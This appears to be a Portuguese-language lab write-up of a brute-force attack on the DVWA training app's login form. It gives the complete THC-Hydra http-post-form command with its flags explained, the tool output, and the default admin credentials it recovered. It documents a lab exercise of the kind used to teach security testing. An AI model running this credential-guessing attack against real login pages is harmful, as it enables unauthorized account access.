# Teste 2 — Automação de Força Bruta em Formulário Web (DVWA)

**Alvo**: `http://172.18.71.128/dvwa/login.php`
**Nível de segurança do DVWA**: **Low**
**Ferramenta**: THC-Hydra (em vez de Medusa — ver nota abaixo)

## Por que Hydra em vez de Medusa?

O desafio original sugeria o uso do Medusa com o módulo `web-form` para essa etapa. Neste teste, optei por usar o **Hydra** com o módulo `http-post-form`, que é funcionalmente equivalente (automatiza o envio de tentativas de login a um formulário HTTP POST) e é amplamente utilizado para este mesmo cenário. A lógica de ataque — tentar várias combinações de usuário/senha contra um endpoint de login — é a mesma.

## Por que funciona em nível Low

No nível **Low** de segurança do DVWA, o formulário de login não possui:
- Token CSRF
- CAPTCHA
- Limitação de tentativas (rate limiting / lockout)

Isso permite que uma ferramenta de automação envie dezenas de requisições por segundo sem qualquer bloqueio, tornando o ataque de força bruta viável e rápido.

## Wordlists

Reaproveitadas as mesmas wordlists do teste de FTP (`users.txt` e `pass.txt`).

## Comando de ataque

```bash
hydra -L users.txt -P pass.txt 172.18.71.128 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

- `-L` / `-P`: wordlists de usuários e senhas
- `http-post-form`: módulo de ataque a formulário HTTP POST
- `/dvwa/login.php`: endpoint do formulário
- `username=^USER^&password=^PASS^&Login=Login`: corpo da requisição, com os placeholders `^USER^` e `^PASS^` substituídos a cada tentativa
- `F=Login failed`: string usada para identificar uma tentativa **falha** (o Hydra interpreta qualquer resposta que não contenha essa string como sucesso)

## Resultado

```
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak
[DATA] max 16 tasks per 1 server, overall 16 tasks, 16 login tries (l:4/p:4), ~1 try per task
[DATA] attacking http-post-form://172.18.71.128:80/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed
[80][http-post-form] host: 172.18.71.128   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```

✅ **Credencial válida encontrada**: `admin` / `password`

Das 16 combinações possíveis (4 usuários × 4 senhas), a combinação correta foi encontrada rapidamente (execução completa em ~1 segundo, evidenciando a ausência de qualquer proteção contra automação no nível Low).

## Validação manual

O login `admin` / `password` foi validado manualmente através do navegador, confirmando acesso ao painel do DVWA.
